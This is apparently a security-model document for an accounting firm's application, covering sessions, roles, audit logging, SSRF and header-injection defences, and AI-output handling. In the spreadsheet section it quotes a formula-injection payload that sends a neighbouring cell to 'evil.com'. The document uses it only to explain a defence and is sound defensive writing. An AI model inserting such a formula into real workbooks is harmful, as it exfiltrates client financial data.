# Security model

This application is public by URL and private by login, and it handles client financial
records. This document states what is enforced today and what each later phase must add.

## Authentication

**Sessions, not JWTs.** A login creates a random 256-bit token, returns it in an HttpOnly
cookie, and stores only its SHA-256 hash. That choice buys immediate revocation: logging
out, changing a password, or an admin deactivating an account kills access on the *next
request*, rather than leaving a valid self-contained token alive until it expires.

Cookie flags: `HttpOnly` always (so no script can read it), `Secure` in production,
`SameSite=Lax`.

**Password hashing** is bcrypt, with a SHA-256 + base64 pre-hash. Without the pre-hash,
bcrypt silently truncates at 72 bytes and a long passphrase would only be verified up to
that point. `tests/test_auth.py::test_long_passwords_are_not_truncated_at_72_bytes` asserts
the fix works.

Password rules: at least 12 characters, mixed case, at least one digit.

**Login does not leak which emails have accounts.** An unknown address and a wrong password
return the same status and the same message, and an unknown address is still verified
against a real bcrypt hash so the two paths take comparable time.

## Authorisation

Four roles in a hierarchy — `viewer` < `staff` < `reviewer` < `admin`. A check for
`reviewer` is satisfied by an admin.

**Protection is the default, not a per-route decision.** `app/main.py` mounts every router
with `Depends(get_current_user)`; only the deliberately public router (health probes and
login) is mounted without it. A new endpoint added to the wrong place fails closed.

Two self-lockout guards: an admin cannot change their own role, and cannot deactivate their
own account. Without them, one careless click can leave a firm with no administrator.

## Audit trail

Every mutating action goes through `write_audit_event` in `app/core/audit.py`. One function
means one place where a field can be forgotten and one place where scrubbing happens.

- `scrub_detail` drops any key that looks like a credential (`password`, `token`,
  `api_key`, `authorization`, …) before it can reach the database.
- The event records actor, action, target type and id, timestamp, IP, and a JSON detail
  blob. The actor's email is denormalised so the trail survives the user record's deletion.
- Failed logins are committed independently, so a rejected request is still recorded.
- **There is no API to modify or delete audit events.** Append-only by surface area, not
  just by convention — `test_there_is_no_endpoint_to_modify_the_audit_trail` asserts it.

## Data handling

- Secrets live only in environment variables. `.env` is gitignored; `.env.example`
  documents variable *names* and nothing else.
- The Karbon client never logs response bodies — only method, path, and status — because
  those bodies contain client data.
- `/api/settings/runtime` reports *whether* credentials are configured, never their values.
- No API response includes a password or a password hash.
- Client documents are written to gitignored storage paths.
- The API container runs as a non-root user.
- The frontend sends `noindex, nofollow`.

## The application never contacts a client

Karbon's API cannot send client emails, so missing-information requests go to the
responsible employee, who emails the client themselves. That makes one invariant
load-bearing, and it is enforced structurally rather than by convention:

`app/notifications/guard.py` checks every outbound recipient against the `users` table
and raises `ExternalRecipientBlocked` unless all of them are active internal users. It
raises rather than filtering, because silently dropping a bad recipient would leave the
queue claiming a message was delivered. The check runs in `notify_staff` *before* the
channel loop, so it holds even on an instance with no channel configured — otherwise a
bad recipient would pass unnoticed until the day someone set up SMTP.

`tests/test_client_requests.py` asserts this directly: a client address, a client address
mixed in with a valid one, and a deactivated user are all rejected.

## Document handling

- Storage is content-addressed by SHA-256, so the stored object can be verified against
  the hash recorded in the audit trail.
- Uploads are size-limited (50 MB default) and MIME-allowlisted; rejections are audited.
- **The declared content type is treated as a claim, not a fact.** `check_content` in
  `app/storage/base.py` reads the leading bytes: an executable or script signature is
  refused under any label, and a signature that contradicts the declared type (a PDF sent
  as an image) is refused too. It deliberately does not demand that every file prove what
  it is — a CSV has no magic bytes and never will — so it refuses the shapes that are never
  a client document rather than accepting only the ones it recognises.
- The local backend resolves every key and refuses anything that escapes the storage
  root; key segments are sanitised before that as a first layer.
- Downloads are audited individually (`document.read`).
- Deletion purges the bytes and keeps a tombstone plus the audit event — spec item 12
  requires the record of deletion to survive the deletion.
- Document contents never enter the audit log; only metadata does.

## Hostile input, and where it gets in

Everything above is about who is allowed to do what. This section is about the data itself.
Client documents, Karbon API responses and model output are all *untrusted input* — a bank
statement is a file somebody else wrote — and each of the following is a place where that
input reached something that would act on it.

### Karbon URLs are not followed off-host

A Karbon document record carries a `DownloadUrl`, and every request this application makes
to Karbon carries the firm's Application ID and Access Key. Following that URL wherever it
points means anything that can influence a Karbon record can point an *authenticated*
request anywhere — at an attacker's server, which then holds the firm's credentials, or at
`169.254.169.254`, Redis or the database, which the attacker cannot reach but this
application can. That is server-side request forgery with a credential leak attached.

`KarbonClient._resolve_url` resolves relative paths against the configured base URL and
refuses any absolute URL whose host is not the Karbon API host or a sibling of the same
registrable domain (so a CDN like `files.karbonhq.com` works). The suffix match is anchored
on a dot, so `evil-karbonhq.com` does not pass as a subdomain of `karbonhq.com`.
`KARBON_ALLOWED_DOWNLOAD_HOSTS` overrides the derivation when a tenant serves documents
from another domain, or when the TLD has more than two labels.

Redirects are followed by hand rather than by `httpx`, with `follow_redirects=False`
everywhere and the host re-checked on every hop, because otherwise a single open redirect
anywhere in Karbon's infrastructure would bounce the credentials to whoever found it. A
plaintext `http://` URL is refused even when the host is right.

A refused URL is logged as an error and the download returns nothing. One hostile document
does not stop the sync for every other client.

### Spreadsheet cells cannot become formulas

The generated workbook is full of text that started outside the firm: payee references from
bank statements, account names the model derived from them, filenames the client chose. An
accountant opens it in Excel, which treats a leading `=`, `+`, `-` or `@` as code. A memo of
`=HYPERLINK("https://evil.com/?d="&B2,"Invoice")` becomes a live link that exfiltrates the
cell next to it when clicked.

`app/output/safe_text.py` prefixes any such string with an apostrophe, which Excel reads as
"this is text". It is applied as a single sweep over the finished workbook in
`_neutralise_formulas` rather than at each of the hundred write sites, because one of those
sites would eventually be added without it. Numbers and dates are untouched — a blanket
prefix would turn every amount in the package into a string.

The `=SUM()` formulas the workbook used to emit were replaced with values computed in
`Decimal`, so no cell in the output is a formula and the sweep has nothing to make an
exception for. That is also the more honest record: a live formula would recompute if
someone edited a cell, silently changing what the file says was prepared.

The same treatment is applied to the audit CSV export, which is the other file this system
hands someone to open in Excel — audit summaries quote filenames, so it is the same attack
with a different delivery route.

### Filenames cannot break out of a header

Filenames come from uploads and from Karbon, and they went straight into
`Content-Disposition`. A quote ends the quoted string early; a CR or LF splits the response
in two and the attacker chooses the second set of headers and the body after it.

`app/core/http.py::content_disposition` emits an ASCII `filename=` reduced to a safe
character set and length, plus an RFC 5987 `filename*=UTF-8''…` so a statement called
`Ríos-2025.pdf` still downloads under its own name. Every download endpoint goes through it.

### Security headers on every response

Set in one middleware in `app/main.py` rather than per route, because the response that
matters most is the one nobody remembered to think about: `X-Content-Type-Options:
nosniff` (a stored file served as text must not be sniffed as HTML and run in the user's
session), `X-Frame-Options: DENY` and a `frame-ancestors 'none'` CSP (the dashboard's
buttons approve financial work and delete client records — it has no business being
framed), `Referrer-Policy: no-referrer` (dashboard URLs contain client and run
identifiers), and a `Permissions-Policy` turning off device APIs the app never uses. HSTS
is added in production only; sending it from a local `http://` dev server would pin a
developer's browser to https on localhost.

These do not replace anything else here. They are the cheap layer that limits what a
mistake elsewhere can become.

### X-Forwarded-For cannot rotate an identity

The login limiter counts failures per email *and* per IP, and the per-IP half is the only
one that catches a password spray — one common password against many accounts never trips a
per-email limit. `X-Forwarded-For` is set by whoever is talking to us, so believing it
unconditionally hands an attacker a fresh address on every request and the per-IP limit
never fires.

`client_ip` believes the header only when `TRUST_PROXY_HEADERS` says a proxy is in front
(true behind Railway's router, which is the normal deployment; set it false if the app is
ever reachable directly). It takes the **rightmost** entry, not the leftmost: a proxy
appends the address it saw, so the last value is the one our own infrastructure added and
everything to the left of it is what the client claimed.

## Sending client data to the AI provider

The bookkeeping engine sends document *text* — extracted from the client's bank
statements, workpapers and schedules — to the Claude API. That is real client financial
data leaving the firm's infrastructure, so the design makes it an explicit act:

- **It is off unless a key is set.** Without `ANTHROPIC_API_KEY` nothing is sent anywhere.
  A run refuses to start with a message naming the missing variable, rather than
  half-running or failing obscurely.
- **The whole test suite runs against a stub.** No test reaches the API, so client-shaped
  fixtures never leave the machine and CI needs no key.
- **What is sent is bounded and recorded.** `AI_MAX_PROMPT_CHARS` caps the payload;
  documents that do not fit are named on the run as a blocking flag rather than dropped
  quietly, so nobody concludes a document was reviewed when it was not.
- **The audit log does not duplicate it.** Runs record counts, confidence and token usage.
  Account names and amounts stay in the tables that need them, out of the trail that gets
  exported.

Documents come from clients and are therefore untrusted input to the model. The engine
treats every field of the response as hostile — amounts re-parsed, balance recomputed,
confidence clamped, flag kinds validated, citations resolved against real rows and left
null when they match nothing. A document that tries to instruct the model can at worst
produce bookkeeping a reviewer rejects; it cannot reach past the schema into the database.

## Internal flags stay internal

Spec item 14 requires that human flags reach only the internal team. Two things enforce it:
the notification guard above means the application cannot email a client at all, and the
client-ready draft is composed from the missing-information list only — never from flag
titles, reasoning, or confidence figures. `tests/test_ai_engine.py` asserts that no flag
title appears in any client-facing draft, and that the draft contains none of the words
"confidence", "journal entry", "flag", "AI" or "model".

## Sending a package back to the client's Karbon file

Upload is the only outward-facing action in this application. Everything else — documents,
runs, decisions, flags — stays inside the firm. Five things guard it:

- **The gate is recomputed at the moment of upload**, not read from the run or from the
  package's stored verdict. A stale answer is wrong in both directions: it would refuse
  work already fixed and pass work whose problems appeared after approval. Because the
  session runs with `expire_on_commit=False`, the gate queries entries and flags rather
  than reading relationship collections that may have been loaded before the last change.
- **A reviewer must approve it**, unless the effective review mode is auto-upload — and
  auto-upload still refuses while any blocking flag is open. A blocking flag overrides the
  review mode rather than being weighed against it.
- **The bytes are verified against their recorded SHA-256** immediately before sending.
  The hash is on the row precisely so it can be checked at the last moment.
- **Upload happens at most once.** A package already in Karbon is never re-sent.
- **Both outcomes are audited.** `output.uploaded` and `output.upload_failed` are separate
  actions, and a tenant with no working upload endpoint is recorded as `unsupported` —
  a capability fact, not a transient failure to retry.

A reviewer cannot approve a package whose validation currently fails. A gate anyone can
wave through is decoration.

## Rules, settings and who can change what

Three levels, and the split is deliberate.

- **Pausing the automation is reviewer-level.** Stopping is the safe direction, and
  someone who has noticed something wrong should not have to find an admin first.
- **Firm-wide settings are admin-level.** The review mode set on the Automation settings
  page decides what happens to work for every client nobody has configured individually —
  which is most of them.
- **Firm-wide rules need an admin, and creating one is always a proposal** — even when an
  admin creates it. Approval is a separate recorded act rather than an accident of who was
  logged in, so the trail always shows a decision (spec item 11).

Every settings change is audited with its old and new value: "who turned auto-upload on?"
is a question the trail has to answer. Setting values are configuration rather than client
data, so recording them is safe and useful.

Rules are never deleted or edited in place. A revision supersedes and links back; retiring
switches a rule off. Both keep the version that explains what an earlier run did — deleting
would remove the explanation for entries that may already have gone to a client.

## Deletion, and what survives it

Spec item 12 requires deletion to remove stored raw files and learning examples while
keeping a minimal record that it happened. Both halves matter, and they pull in opposite
directions, so the split is explicit:

**Destroyed**: the stored bytes (purged from the document store), the run and everything
it produced — journal entries, decisions, flags — the generated Excel packages, the
missing-information requests, and the rules scoped to that client or work item.

**Kept**: a `deletion_records` row and the audit events. The record carries scope, counts,
the client's name, who asked, when, and why. It carries no account names, filenames or
amounts — a record listing what it destroyed would defeat the deletion. It keeps the
client's name and the counts because a record that cannot say *whose* data it removed, or
how much, cannot demonstrate a request was honoured.

**Kept and reported**: firm-wide rules learned from that client's corrections. Once an
admin has approved one it is firm policy, and removing it would silently change how every
other client is booked. The preview names them; an operator can include them explicitly if
that is genuinely what the request requires.

**Not touched**: a package already uploaded to Karbon. Deleting here removes this system's
copy; the file in the client's Karbon Documents tab has to be removed there. The preview
says so rather than leaving the operator to assume otherwise.

Ordering is bytes first, then the row. A crash between the two leaves a row marked deleted
whose bytes are already gone — recoverable and honest. The other order would leave orphaned
bytes in the store that nothing points at, which is the failure that matters here.

Deletion is admin-only and two-step: preview, then execute with a reason and the counts
echoed back. If the data changed in between, it is refused. The deletion *history* is
readable by any reviewer, because checking a privacy request was honoured should not depend
on the person who carried it out.

Exporting the audit history is itself audited. An export copies the firm's whole record of
who did what into a file that leaves the system.

## Who signed the file

`run.approved_by` records that somebody said yes. A file also records *which* people acted
in *which* capacities: preparer, reviewer, partner, each with a date and an optional note.

One person cannot hold two capacities on the same run — a review you performed on your own
work is not a review, and letting one login satisfy both would make the file assert
something that did not happen. A sign-off is withdrawn deliberately, by the person who
signed or by an administrator, and the withdrawal is audited; nobody else can quietly take
a partner's name off a file that has already gone out.

Sign-off deliberately does **not** gate upload. The gate is about the work — does it
balance, are the flags resolved, do the opening balances tie — and a partner signature does
not make unbalanced entries balance. Mixing the two would let a signature paper over a
failing check, which is the opposite of what a signature is for.

## What the T2 layer refuses to decide

The tax layer is the place where an "AI bookkeeping" system would be most tempted to overstep,
so the boundary is drawn in code rather than in a policy.

**Arithmetic is automated. Judgement is not.** A UCC continuity, a trial balance grouped by
GIFI code, and HST filed against HST per the books are arithmetic on known figures — getting
one wrong is a mistake, not an opinion, so the system does them. Whether a meal is caught by
s.67.1, whether a shareholder loan falls inside the s.15(2) window, what CCA to claim this
year — these have filing consequences. For those the system lays out the worksheet, proposes
a candidate figure with a note saying which account it came from, adds the column up, and
stops.

`ScheduleOneItem.is_confirmed` is what carries that distinction, and it is load-bearing.
A proposed amount is a suggestion with an account reference attached; a confirmed amount is
the accountant's figure. They are never rendered as the same thing: an unconfirmed line is
visibly unconfirmed, the total is labelled *provisional* until every line with a figure on
it has been confirmed, and the Excel package writes "NOT CONFIRMED" against each one.
Re-proposing never overwrites a confirmed line — once a person has put their figure on the
worksheet, nothing recomputes it away.

`proposed_amount` carries the other half of it. Confirming a line at something other than
the figure the system worked out is an **override**, and an override has to stay visible:
the proposal is kept, the amount column shows the superseded figure struck through, and the
basis is rewritten to record that a person took a different view. Leaving the proposal's
arithmetic in place beside a different number would produce a working paper that argues
with itself, and a reviewer could not tell whether the number or the note was the wrong
one. That a human disagreed with the machine is exactly the line a reviewer should read
first, so it is never quietly overwritten.

Three related refusals:

- **A CCA claim is not maximised for you.** Claiming less than the maximum is an ordinary,
  deliberate decision — a corporation with a loss usually claims nil to preserve the UCC —
  so the claim is stored separately from the maximum and defaults to it rather than being
  fixed at it. A claim *above* the maximum is capped, because that is an error and not a
  decision.
- **The two watches report, they do not characterise.** A shareholder loan in debit names
  s.15(2) and s.80.4 and says what to check; it does not say whether either applies, which
  depends on when the amounts arose. An HST difference is stated with its likely causes,
  not with a conclusion.
- **Tax rates are reference data the firm maintains, not a calculation.** Nothing computes
  a provision from them. Rates change most years and vary by province, and a rate hardcoded
  in an application is wrong the moment a budget passes; they are here so the person doing
  that work has the firm's own agreed figures to hand. Admins edit them, staff read them.

The first-year CCA factor is stored per pool for the same reason. The half-year rule's
replacement, the Accelerated Investment Incentive, is being phased out on a legislated
schedule, and **this system does not track that schedule** — the note beside Schedule 8 says
so on screen rather than leaving somebody to assume it does.

Nothing in this layer changes who can see what: the same role checks and the same audit
events apply, and none of it is ever sent to a client.

## Known gaps

Every phase in the roadmap is built, so these are open items rather than scheduled work.

| Gap | Where it stands |
|---|---|
| Virus and malware scanning | Uploads are MIME-allowlisted, size-capped, and refused outright if their bytes are an executable or a script. That is not virus scanning — a malicious macro in a genuine `.xlsx` passes all of it. Worth adding a real scanner before a client can upload into a shared tenant. |
| Rate limiting beyond login | Only `/api/auth/login` is throttled. An authenticated user can call any other endpoint as fast as they like. That is a resource concern rather than a data-exposure one, since every other endpoint requires a session and enforces a role. |
| Automatic retention expiry | Deletion is on request. Nothing ages data out on its own, so a firm with a stated retention period has to enforce it by hand. |
| Firm-wide rule text | A firm-wide rule's match text is written by a reviewer looking at one client's transactions, so it can carry that client's detail into every other client's prompt. Admin approval is the control; a reviewer approving one should read it with that in mind. |
| Optional MFA | Spec item 7 lists it as a later addition. Not built. |
| GIFI code list is a working subset | `app/services/gifi.py` carries the codes a typical owner-managed CCPC needs, not the CRA's full index. Any four-digit code can be entered by hand, so this constrains suggestions rather than filings — but an unusual mapping should be checked against the CRA's own index. |
| Accelerated Investment Incentive phase-out | Not tracked. The first-year factor is per pool and defaults to the half-year rule; the on-screen note says the schedule is the accountant's to check. |
| Karbon upload and webhooks | Unverified against a real tenant — see `docs/karbon-capabilities.md`. The code reports `unsupported` rather than guessing. |

## Reporting

If you find a security problem in this application, raise it privately with the firm's
technical contact rather than opening a public issue.

## Correcting the machine's work

A reviewer can now change a prepared journal entry rather than only approving or rejecting
it. Three things make that safe to allow:

- **The model's original proposal is snapshotted** on the first edit and never overwritten
  by a later one. "What did the AI actually say, before anyone touched it?" stays answerable
  for the life of the run — which is the question that matters if the work is questioned.
- **A locked period refuses the edit.** Once a return is filed the year is closed, and the
  lock stops the automated path as well as the human one. Reopening takes an administrator
  and is audited.
- **A correction invalidates any earlier sign-off.** The entry returns to pending, because
  the approval was of different figures.

`journal_entry.edited` is a separate audit action from `journal_entry.reviewed`: approving
the model's work and changing it are different acts, and a file review has to tell them
apart. The event carries counts and whether the entry balances — never an account name or
an amount, which stay in the tables that need them and out of the trail that gets exported.
